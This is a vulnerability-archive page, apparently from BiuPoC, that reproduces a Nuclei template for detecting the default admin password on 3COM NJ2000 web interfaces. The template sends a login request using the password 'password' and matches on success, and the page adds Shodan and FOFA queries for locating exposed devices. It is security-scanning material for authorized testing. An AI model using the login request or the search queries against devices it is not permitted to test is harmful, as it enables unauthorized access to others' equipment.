---
title: '3com-nj2000-default-login: 3COM NJ2000 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 3COM NJ2000
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3com/3com-nj2000-default-login.yaml
biupoc_url: https://poc.biu.life/ti/h3fmouWm-2AiUT9t12ngb0zYVYvDx7xMYZJCHczBvbGXsuqgBqDdvWHB5Up931qhY2pc-NYnfkwtCqDjnO2wuaXgIBNi
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3com/3com-nj2000-default-login.yaml
- https://s4e.io/tools/3com-nj2000-default-login-scanner
- https://www.manualslib.com/manual/204158/3com-Intellijack-Nj2000.html?page=12
- https://router-network.com/3com-router-login
- https://modemly.com/login-to-3Com
- https://portforward.com/3com/passwords/
- https://www.manualslib.com/manual/1116749/Hp-Nj2000.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/3com/3com-nj2000-default-login.yaml
- https://support.hpe.com/hpesc/public/docDisplay?docId=c02583175&docLocale=en_US
---

# 3com-nj2000-default-login: 3COM NJ2000 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h3fmouWm-2AiUT9t12ngb0zYVYvDx7xMYZJCHczBvbGXsuqgBqDdvWHB5Up931qhY2pc-NYnfkwtCqDjnO2wuaXgIBNi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：3COM NJ2000
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

3COM NJ2000 contains a default login vulnerability. Default admin login password of 'password' was found. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.shodan: http.title:"ManageEngine Password"fofa: body="NJ2000"

## PoC

```yaml
id: 3com-nj2000-default-login

info:
  name: 3COM NJ2000 - Default Login
  author: daffainfo
  severity: high
  description: 3COM NJ2000 contains a default login vulnerability. Default admin login password of 'password' was found. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.manualslib.com/manual/204158/3com-Intellijack-Nj2000.html?page=12
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"ManageEngine Password"
    fofa-query: body="NJ2000"
  tags: default-login,3com,nj2000,vuln

http:
  - raw:
      - |
        POST /login.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        password=password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title>3Com Corporation Web Interface</title>'
          - '<frame name="mainFrame" src="blank.html">'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022035fb6f317e951b2ce2d51a71d52c35a4e36018b6374c67413c32f36029e407da022100c5336ba33bebdb7715c1422744909824d1825a23e1d1ae1cd03197afcad11510:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_3com-nj2000-default-login-3com-nj2000-default-login.yaml`](../../pocs/2025/2025_3com-nj2000-default-login-3com-nj2000-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3com/3com-nj2000-default-login.yaml
- https://s4e.io/tools/3com-nj2000-default-login-scanner
- https://www.manualslib.com/manual/204158/3com-Intellijack-Nj2000.html?page=12
- https://router-network.com/3com-router-login
- https://modemly.com/login-to-3Com
- https://portforward.com/3com/passwords/
- https://www.manualslib.com/manual/1116749/Hp-Nj2000.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/3com/3com-nj2000-default-login.yaml
- https://support.hpe.com/hpesc/public/docDisplay?docId=c02583175&docLocale=en_US
